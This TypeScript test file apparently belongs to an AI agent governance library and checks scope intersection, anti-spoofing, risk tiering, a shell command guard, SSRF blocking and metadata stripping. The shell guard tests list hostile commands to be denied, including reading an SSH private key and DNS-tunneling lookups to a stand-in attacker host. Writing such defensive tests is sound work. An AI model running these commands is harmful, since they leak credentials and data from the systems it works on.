/**
 * Stage 5 tests for @meowai/core OBO intersection, principal anti-spoofing, risk tiering,
 * blind approval classifier, Shell AST redirects/DNS tunneling, Port 53 SSRF,
 * PNG/PDF/malformed-JPEG metadata stripping & OrphanSandboxReaper.
 */

import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import { describe, expect, it } from "vitest";

import {
  ActionRiskLevel,
  BlindToolApprovalClassifier,
  CoreShellAstGuard,
  DialTimeDnsPinningGuard,
  OrphanSandboxReaper,
  PendingStartJournal,
  PrincipalSpoofingError,
  ShellDecision,
  SsrfBlockedError,
  assertNoPrincipalSpoofing,
  classifyActionRisk,
  createBlindApprovalRequest,
  intersectOnBehalfOfScopes,
  stripEgressFileMetadata,
} from "../src/index.js";

function makePng(chunks: ReadonlyArray<readonly [string, Buffer]>): Buffer {
  const parts: Buffer[] = [Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])];
  for (const [ctype, payload] of chunks) {
    const len = Buffer.alloc(4);
    len.writeUInt32BE(payload.length, 0);
    parts.push(len, Buffer.from(ctype, "ascii"), payload, Buffer.alloc(4));
  }
  return Buffer.concat(parts);
}

describe("Stage 5 MeowCore Governance, Shell AST, SSRF, Metadata & Sandbox Reaper", () => {
  it("enforces OBO intersection, Option A anti-spoofing, never-default-low risk & blind classifier 3-strike breaker", () => {
    // 1. On-Behalf-Of permission intersection
    expect(intersectOnBehalfOfScopes(["read", "write", "admin"], ["read", "metrics"])).toEqual([
      "read",
    ]);
    expect(intersectOnBehalfOfScopes(["read", "write"], null)).toEqual(["read", "write"]);

    // 2. Option A Fail-Closed anti-spoofing (matching allowed, recursive conflict denied)
    expect(() =>
      assertNoPrincipalSpoofing(
        { tenant_id: "t_auth", nested: [{ user_id: "u_auth" }] },
        { authenticatedTenantId: "t_auth", authenticatedUserId: "u_auth" },
      ),
    ).not.toThrow();

    try {
      assertNoPrincipalSpoofing(
        { payload: { user_id: "u_victim" } },
        { authenticatedTenantId: "t_auth", authenticatedUserId: "u_auth" },
      );
      expect.unreachable("Expected PrincipalSpoofingError");
    } catch (err) {
      expect(err).toBeInstanceOf(PrincipalSpoofingError);
      expect((err as PrincipalSpoofingError).error_code).toBe("PRINCIPAL_SPOOFING_DENIED");
    }

    // 3. Option A Pre-Action Gate: unclassified/new tools NEVER default to LOW
    expect(classifyActionRisk({ toolName: "read_file", permissionTier: "L0_READ" })).toBe(
      ActionRiskLevel.LOW,
    );
    expect(classifyActionRisk({ toolName: "custom_new_action", permissionTier: "L0_READ" })).toBe(
      ActionRiskLevel.MEDIUM,
    );
    expect(classifyActionRisk({ toolName: "custom_new_action" })).toBe(ActionRiskLevel.MEDIUM);
    expect(classifyActionRisk({ toolName: "send_webhook", isEgress: true })).toBe(
      ActionRiskLevel.HIGH,
    );
    expect(classifyActionRisk({ toolName: "drop_db", permissionTier: "L3_FORBIDDEN" })).toBe(
      ActionRiskLevel.CRITICAL,
    );

    // 4. Blind approval classifier trips to DEFAULT after 3 consecutive blocks
    const clf = new BlindToolApprovalClassifier({ consecutiveBlockLimit: 3 });
    const req = createBlindApprovalRequest({
      userIntent: "deploy change",
      toolName: "custom_write",
      arguments: { target: "cfg.yaml" },
      riskLevel: ActionRiskLevel.MEDIUM,
    });
    expect("tool_output" in req).toBe(false);
    const d1 = clf.evaluate(req);
    const d2 = clf.evaluate(req);
    const d3 = clf.evaluate(req);
    expect(d1.approved).toBe(false);
    expect(d1.tripped_to_default).toBe(false);
    expect(d2.approved).toBe(false);
    expect(d2.tripped_to_default).toBe(false);
    expect(d3.approved).toBe(false);
    expect(d3.tripped_to_default).toBe(true);
    expect(clf.tripped_to_default).toBe(true);
  });

  it("blocks shell redirects/vars/DNS tunneling, Port 53 SSRF & strips PNG/PDF/malformed-JPEG metadata fail-closed", () => {
    const guard = new CoreShellAstGuard();
    expect(guard.evaluate("echo hi > /tmp/out").decision).toBe(ShellDecision.DENY);
    expect(guard.evaluate("cat $HOME/.ssh/id_rsa").decision).toBe(ShellDecision.DENY);
    expect(guard.evaluate("(ls -la)").decision).toBe(ShellDecision.DENY);
    expect(guard.evaluate("echo {a,b}").decision).toBe(ShellDecision.DENY);
    expect(guard.evaluate("dig secret.attacker.example").decision).toBe(ShellDecision.DENY);
    expect(guard.evaluate("nslookup leak.attacker.example").decision).toBe(ShellDecision.DENY);
    expect(guard.evaluate("git status").decision).toBe(ShellDecision.ALLOW);

    const pinGuard = new DialTimeDnsPinningGuard({
      allowedDomains: ["api.example.com"],
      resolverOverride: { "api.example.com": ["93.184.216.34"] },
    });
    expect(() => pinGuard.validateAndPin("https://api.example.com:53/dns")).toThrow(
      SsrfBlockedError,
    );
    expect(() => pinGuard.validateAndPin("https://api.example.com:53/dns")).toThrow(
      /SSRF_BLOCKED_DNS_PORT/,
    );

    const png = makePng([
      ["IHDR", Buffer.alloc(13)],
      ["tEXt", Buffer.from("Author\0secret_user", "latin1")],
      ["eXIf", Buffer.from("GPS_COORDS", "latin1")],
      ["IDAT", Buffer.from("imgdata", "latin1")],
      ["IEND", Buffer.alloc(0)],
    ]);
    const [strippedPng, pngStrippedCount] = stripEgressFileMetadata({
      mimeType: "image/png",
      raw: png,
    });
    const pngBuf = Buffer.from(strippedPng);
    expect(pngStrippedCount).toBe(2);
    expect(pngBuf.includes(Buffer.from("tEXt"))).toBe(false);
    expect(pngBuf.includes(Buffer.from("eXIf"))).toBe(false);
    expect(pngBuf.includes(Buffer.from("IDAT"))).toBe(true);

    expect(() =>
      stripEgressFileMetadata({
        mimeType: "image/png",
        raw: Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00]),
      }),
    ).toThrow(/PNG|TRUNCATED|MALFORMED/i);

    expect(() =>
      stripEgressFileMetadata({
        mimeType: "image/jpeg",
        raw: Buffer.concat([Buffer.from([0xff, 0xd8]), Buffer.from("NOT_A_MARKER")]),
      }),
    ).toThrow(/JPEG|MALFORMED/i);

    const pdf = Buffer.from(
      "%PDF-1.7\n<x:xmpmeta>PRIVATE_XMP</x:xmpmeta>\n/Author <4A6F686E>\n/Annots 12 0 R\n",
      "latin1",
    );
    const [strippedPdf] = stripEgressFileMetadata({ mimeType: "application/pdf", raw: pdf });
    const pdfText = Buffer.from(strippedPdf).toString("latin1");
    expect(pdfText).not.toContain("PRIVATE_XMP");
    expect(pdfText).not.toContain("4A6F686E");
    expect(pdfText).toContain("/Annots []");
  });

  it("reaps expired orphan sandboxes ONLY after verified destruction", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "mc_s5_reaper_"));
    try {
      const journal = new PendingStartJournal(path.join(tmpDir, "pending.json"));
      journal.recordPending("sbx_old", { started_at: 100.0 });
      journal.recordPending("sbx_keep", { started_at: 100.0 });
      journal.recordPending("sbx_fresh", { started_at: 990.0 });
      const reaper = new OrphanSandboxReaper(journal, { defaultTtlSeconds: 60.0 });

      const reaped = await reaper.reapExpired(async (sbxId) => sbxId === "sbx_old", {
        nowEpochSeconds: 1000.0,
      });
      expect(reaped).toEqual(["sbx_old"]);
      expect(journal.listPending()).toEqual(["sbx_fresh", "sbx_keep"]);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
